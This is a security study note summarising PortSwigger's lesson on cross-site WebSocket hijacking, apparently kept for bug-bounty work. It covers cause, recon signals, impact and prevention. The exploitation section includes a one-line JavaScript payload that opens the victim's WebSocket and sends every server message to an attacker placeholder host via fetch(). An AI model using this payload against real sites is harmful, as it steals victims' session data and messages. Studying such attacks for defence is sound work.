# Extraction: PortSwigger - Cross-site WebSocket hijacking (CSWSH)

- Vuln type / sub-variant: CSWSH = a CSRF vulnerability on the WebSocket HANDSHAKE.
- Target type: apps whose WS handshake relies SOLELY on cookies for session handling, with no CSRF token / unpredictable value.
- Recon signal: handshake request authenticated only by a Cookie, no token (Sec-WebSocket-Key is anti-caching, NOT auth). Origin header not validated.
- Root cause: WebSockets are not bound by the Same-Origin Policy, so a malicious page can open a cross-origin WS and the browser auto-sends the victim's cookie; the app handles the connection in the victim's session.
- Exploitation steps: find a cookie-only, token-less handshake; from an attacker page open new WebSocket('wss://victim/...'); then send messages to perform actions, send messages to retrieve data, OR just wait for incoming messages carrying sensitive data (e.g. chat history on connect). Classic payload:
  var ws=new WebSocket('wss://vuln/chat'); ws.onopen=()=>ws.send('READY'); ws.onmessage=e=>fetch('https://attacker/?'+encodeURIComponent(e.data));
  (exfiltrates every server message, incl. the victim's history). Delivered to the victim via the exploit server.
- Bypasses used: no Origin check / no CSRF token on the handshake.
- Impact: TWO-WAY (worse than normal CSRF) - perform unauthorized actions as the victim AND read sensitive server->client data (session data, chat history, credentials).
- Bounty: n/a (reference); real analogues in notes 05 (Coda $800) and Gitpod 2023.
- One-line lesson: if the WS handshake is authenticated only by a cookie with no CSRF token, an attacker page opens the WS in the victim's session and gets two-way read/write - review every handshake for CSRF protection and Origin validation.
- Prevention: CSRF token / unpredictable value in the handshake; validate the Origin header against an allowlist; SameSite cookies.
- Source: PortSwigger Web Security Academy, Cross-site WebSocket hijacking. https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking
